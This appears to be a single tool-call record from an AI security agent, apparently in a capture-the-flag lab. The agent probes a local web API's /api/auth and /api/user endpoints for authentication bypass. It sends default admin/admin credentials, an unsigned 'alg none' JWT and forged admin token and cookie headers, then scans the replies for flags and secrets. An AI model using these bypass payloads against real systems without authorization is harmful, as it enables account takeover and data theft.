# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 测试认证字段与Token绕过","directly_call_identifier":"probe_auth_fields_and_user_token","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32847","body":"{\"username\":\"admin\",\"password\":\"admin\"}","concurrent":5,"delay-seconds":0,"headers":"Content-Type: application/json\nContent-Type: application/json\nContent-Type: application/json\nContent-Type: application/json\nContent-Type: application/json\nAuthorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.\nAuthorization: Bearer admin\nX-Token: admin\nCookie: session=admin","https":"auto","keyword":"flag,gold,bucket,token,secret,key,admin,user,error,valid,success,missing","max-body-size":4096,"method":"POST","paths":"/api/auth\n/api/auth\n/api/auth\n/api/auth\n/api/auth\n/api/user\n/api/user\n/api/user\n/api/user","redirect-times":3,"timeout":10},"next_movements":[{"id":"probe_auth_endpoint","op":"doing"},{"id":"probe_user_token_bypass","op":"doing"}]}
```

